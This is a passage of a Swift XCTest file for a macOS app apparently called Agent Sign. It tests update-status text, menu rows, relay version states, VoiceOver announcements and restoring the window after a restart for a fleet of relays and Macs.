        XCTAssertNil(fleet { $0.started = false; $0.hasPrepared = true }.readyUpdate, "it is installed")
        XCTAssertEqual(fleet(part(.relay, .needsYou, .behind)) { $0.started = false }.readyUpdate, "1.5.0", "this Mac has nothing to prepare")
        XCTAssertEqual(line(fleet { $0.release = .checkFailed(next: nil); $0.checksByItself = false }).sentence, "Click Check now to try again.")
    }

    func testTheTwoSwitches() throws {
        let suite = "agent-sign-checks-test", d = try XCTUnwrap(UserDefaults(suiteName: suite))
        d.removePersistentDomain(forName: suite)
        defer { d.removePersistentDomain(forName: suite) }
        XCTAssertTrue(DeskSettings.checks(d))
        XCTAssertFalse(DeskSettings.installs(d))
        d.set(true, forKey: DeskSettings.autoKey)
        XCTAssertTrue(DeskSettings.installs(d))
        DeskSettings.setChecks(false, d)
        XCTAssertFalse(DeskSettings.checks(d) || DeskSettings.installs(d))
        DeskSettings.setChecks(true, d)
        XCTAssertFalse(DeskSettings.installs(d), "it does not come back by itself")
    }

    // MARK: Other places

    func testTheOverviewAndTheMenu() {
        func notice(_ f: FleetSnapshot) -> FleetText.Notice? { FleetText.notice(f, time) }
        XCTAssertNil(notice(fleet()))
        XCTAssertNil(notice(fleet { $0.release = .checkFailed(next: nil) }), "it tries again by itself")
        XCTAssertNil(notice(fleet { $0.notes = [.signers] }), "there is nothing to do")
        let runs = fleet(part(.macRelay, .updating, .building) { $0.step = .init(2, of: 4) })
        XCTAssertEqual(notice(runs), .init(kind: .running, tone: .busy, title: "Update 1.5.0: 3 of 4 done", second: "mini: building, step 2 of 4", part: "rk2"))
        XCTAssertEqual(notice(fleet { $0.doneAt = self.now - 60; $0.doneParts = 1 })?.second, "1 part updated today, 09:40.")

        func menu(_ f: FleetSnapshot, waiting: Bool = false) -> [MenuRow] {
            var s = DeskSnapshot(relays: [.init(name: "vm", url: "https://vm.example.com", rk: "rk1", reachable: true)], keys: [.init(name: "mac-git", fingerprint: "", isEnclave: true)], polled: true, fleet: f)
            if waiting { s.waiting = [.init(id: "r", relay: "vm", act: "x", expires: now + 30)] }
            return DeskMenu.rows(s, now: now, locale: Locale(identifier: "en_GB"), timeZone: .gmt).filter {
                if case .item(let i) = $0 { return i.title.localizedCaseInsensitiveContains("update") } else { return false }
            }
        }
        XCTAssertEqual(menu(fleet()), [])
        XCTAssertEqual(menu(runs), [], "it needs nobody")
        let off = fleet(part(.relay, .needsYou, .off))
        XCTAssertEqual(menu(off), [.item(.init(title: "Update 1.5.0: 3 of 4 done", second: "vm needs you: turn updates on there, once.", mark: .notice, action: .open(.part("rk1"))))])
        let ready = fleet(part(.mac, .needsYou, .behind)) { $0.started = false }
        XCTAssertEqual(menu(ready), [], "it is not prepared yet")
        let prepared = fleet(part(.mac, .needsYou, .behind)) { $0.started = false; $0.hasPrepared = true }
        XCTAssertEqual(menu(prepared), [.item(.init(title: "Install update 1.5.0", action: .updateAll))])
        XCTAssertEqual(menu(prepared, waiting: true), [], "the request is the only thing to do")
        let n = DeskNavigation()
        n.go(.part("rk1"))
        XCTAssertEqual(n.tab, .updates)
        XCTAssertEqual(n.open, [DeskNavigation.partRow("rk1")])
    }

    func testARelayThatIsTooNew() {
        var s = DeskSnapshot(relays: [.init(name: "vm", url: "https://vm.example.com", rk: "rk1", reachable: false)], keys: [.init(name: "mac-git", fingerprint: "", isEnclave: true)], polled: true)
        s.fleet.newerRelay = "vm"
        XCTAssertEqual(DeskStatus(s, time: time).title, "Update this Mac")
        XCTAssertEqual(DeskStatus(s, time: time).step, .updateAll)
        XCTAssertEqual(DeskHeadline(s).icon, .trouble)
        // The desk finds it in what it stored about the relay.
        var f = fleet(part(.relay, .waiting, .away))
        let e = RelayError("vm is newer than this app. Update Agent Sign on this device")
        f.add(["rk1": RelayRecord(lastAnswer: now, fault: RelayFault(e, at: now))], away: ["rk1"])
        XCTAssertEqual(f.newerRelay, "vm")
        XCTAssertEqual(f.parts[0].trouble, "vm runs a newer Agent Sign. Update this Mac.")
        f = fleet(part(.relay, .needsYou, .error))
        f.add(["rk1": RelayRecord(fault: RelayFault(RelayError("unauthorized", status: 401), at: now))], away: ["rk1"])
        XCTAssertEqual(FleetText.row(f.parts[0], in: f, time).state, "Does not know this Mac. Pair it again.")
        f = fleet()
        f.add(["rk1": RelayRecord(fault: RelayFault(RelayError("unauthorized", status: 401), at: now))], away: [])
        XCTAssertFalse(f.parts[0].unpaired, "it answers again")
    }

    func testTheVersionOfARelay() throws {
        XCTAssertNil(RelayVersion("other", fleet()))
        XCTAssertNil(RelayVersion("rk1", fleet(part(.relay, .waiting, .notSeen) { $0.version = "" })))
        let current = try XCTUnwrap(RelayVersion("rk1", fleet()))
        XCTAssertEqual([current.text, current.state(time)], ["1.5.0", "Up to date"])
        XCTAssertFalse(current.isBehind)
        let behind = try XCTUnwrap(RelayVersion("rk1", fleet(part(.relay, .needsYou, .behind))))
        XCTAssertTrue(behind.isBehind)
        XCTAssertEqual(behind.state(time), "Behind. The newest release is 1.5.0.")
        XCTAssertEqual(try XCTUnwrap(RelayVersion("rk1", fleet(part(.relay, .needsYou, .off)))).state(time), "Updates are off on this relay")
        let r = DeskSnapshot.RelayInfo(name: "vm", url: "https://vm.example.com", rk: "rk1", reachable: true)
        XCTAssertEqual(r.state(time, behind: "1.4.0").text, "Connected. Version 1.4.0 is behind.")
    }

    func testTheNewsForVoiceOver() {
        func news(_ a: FleetSnapshot, _ b: FleetSnapshot) -> [String] { FleetText.news(from: a, to: b, time) }
        let runs = fleet(part(.relay, .updating, .building), part(.mac, .waiting, .queued))
        XCTAssertEqual(news(runs, fleet(part(.relay, .updating, .installing), part(.mac, .waiting, .queued))), [], "no step")
        XCTAssertEqual(news(runs, fleet(part(.mac, .updating, .building))), ["vm is done, 3 of 4"])
        XCTAssertEqual(news(runs, fleet(part(.relay, .needsYou, .off), part(.mac, .waiting, .queued))), ["vm needs you: turn updates on there, once."])
        XCTAssertEqual(news(runs, fleet()), ["Everything is up to date (1.5.0)"])
        XCTAssertEqual(news(fleet(), fleet()), [])
        let p = part(.relay, .needsYou, .off)
        XCTAssertEqual(FleetText.spoken(p, FleetText.row(p, in: fleet(p), time)), "vm, needs attention, updates are off on this relay, version 1.4.0")
    }

    // MARK: The window after a restart

    func testTheWindowComesBackAfterARestart() throws {
        _ = NSApplication.shared
        let suite = "agent-sign-restart-test", d = try XCTUnwrap(UserDefaults(suiteName: suite))
        d.removePersistentDomain(forName: suite)
        defer { d.removePersistentDomain(forName: suite) }
        func fresh() -> DeskWindowController { DeskWindowController(model: DeskModel(DeskSnapshot(polled: true))) }
        // A closed window stays closed.
        let closed = fresh()
        closed.prepare()
        closed.keepForRestart(in: d, now: now)
        let a = fresh()
        a.showAfterRestart(from: d, now: now)
        XCTAssertNil(a.window)

        closed.window?.setFrameOrigin(NSPoint(x: -20_000, y: -20_000))
        closed.window?.orderFrontRegardless()
        closed.keepForRestart(in: d, now: now)
        closed.window?.orderOut(nil)
        let b = fresh()
        b.showAfterRestart(from: d, now: now + 5)
        defer { b.window?.orderOut(nil) }
        XCTAssertEqual(b.navigation.tab, .updates)
        XCTAssertEqual(b.window?.isVisible, true)
        XCTAssertEqual(b.window?.isKeyWindow, false)
        // Only once, and not after a restart that did not happen.
        let c = fresh()
        c.showAfterRestart(from: d, now: now + 6)
        XCTAssertNil(c.window)
        b.keepForRestart(in: d, now: now)
        c.showAfterRestart(from: d, now: now + 301)
        XCTAssertNil(c.window)
    }
}
#endif
